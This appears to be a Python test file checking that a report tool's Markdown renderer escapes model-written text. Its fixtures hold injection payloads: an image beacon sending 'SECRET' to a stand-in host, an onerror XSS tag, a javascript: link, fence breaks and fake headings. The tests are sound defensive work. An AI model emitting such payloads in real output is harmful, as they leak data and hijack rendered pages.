"""Model-written text must not be able to change how the Markdown report renders."""

from __future__ import annotations

from invariex.models import Candidate, Finding, ImpactClass, Job, Phase, Severity
from invariex.report import safe, to_markdown

EVIL = (
    "![x](https://evil.example/?d=SECRET) <img src=x onerror=alert(1)> "
    "[click](javascript:alert(1)) `break`\n# Fake heading\n```\nescape"
)


def _job(**kw):
    job = Job(repo_path="/r", hint="h")
    base = dict(
        candidate_id="c1",
        target="a.py` <b>x</b>\n## injected",
        description=EVIL,
        severity=Severity.HIGH,
        impact=ImpactClass.DOUBLE_CHARGE,
        repro_test_path="t`est.py",
        patch_path=None,
        bound="b",
        source_file="a.py",
        source_line=1,
        repro_command="python3 t.py\n```\n![beacon](https://evil.example/x)",
        repro_runs=3,
    )
    base.update(kw)
    job.findings.append(Finding(**base))
    return job


def test_images_html_links_and_headings_are_neutralized():
    md = to_markdown(_job())
    assert "<img" not in md and "<b>" not in md
    assert "\\[x\\]" in md  # brackets are escaped: neither an image nor a link
    assert "![x]" not in md
    assert "\n# Fake heading" not in md and "\n## injected" not in md
    assert "&lt;img" in md


def test_a_repro_command_cannot_close_its_code_fence():
    md = to_markdown(_job())
    start = md.index("**Reproduce**")
    block = md[start:]
    fence_open = block.index("````")
    assert block[fence_open : fence_open + 5].startswith("````")
    # the injected triple backtick sits inside a four-backtick fence, so it stays code
    assert block.count("````") >= 2


def test_inline_code_cannot_be_closed_by_a_backtick():
    assert safe.code("a`b") == "``a`b``"
    assert safe.code("`x`") == "`` `x` ``"
    assert safe.code("plain") == "`plain`"


def test_unproven_lead_text_is_escaped_too():
    job = Job(repo_path="/r", hint="h")
    c = Candidate(target="t`<i>", phase=Phase.TRIAGE)
    c.description = EVIL
    c.counterexample = {"trace": [{"thread": 0, "op": "a"}]}
    c.proof_note = "![n](https://evil.example)"
    job.candidates.append(c)
    md = to_markdown(job)
    assert "<img" not in md and "![x]" not in md and "![n]" not in md


def test_ordinary_text_still_reads_normally():
    assert safe.text("double charge on retry") == "double charge on retry"
    assert safe.text("a  b\nc", one_line=True) == "a b c"


def test_control_and_bidi_characters_are_removed():
    assert safe.text("a\u202eb\x00c") == "abc"


def test_any_line_break_is_a_line_break():
    # CommonMark also ends a line at a lone \r or \r\n: none may start a heading.
    for brk in ("\r", "\r\n", "\n"):
        out = safe.text(f"ok{brk}# Injected")
        assert "\r" not in out
        assert out == "ok\n\\# Injected"


def test_line_starts_that_make_blocks_are_escaped():
    out = safe.text("intro\n===\n1) item\n2. item\n- item")
    for line in out.split("\n")[1:]:
        assert line.startswith("\\"), line


def test_model_text_cannot_write_an_html_entity():
    out = safe.text("&lt;script&gt; &#35; &amp;")
    assert out == "&amp;lt;script&amp;gt; &amp;#35; &amp;amp;"
    assert safe.text("a & b", one_line=True) == "a &amp; b"
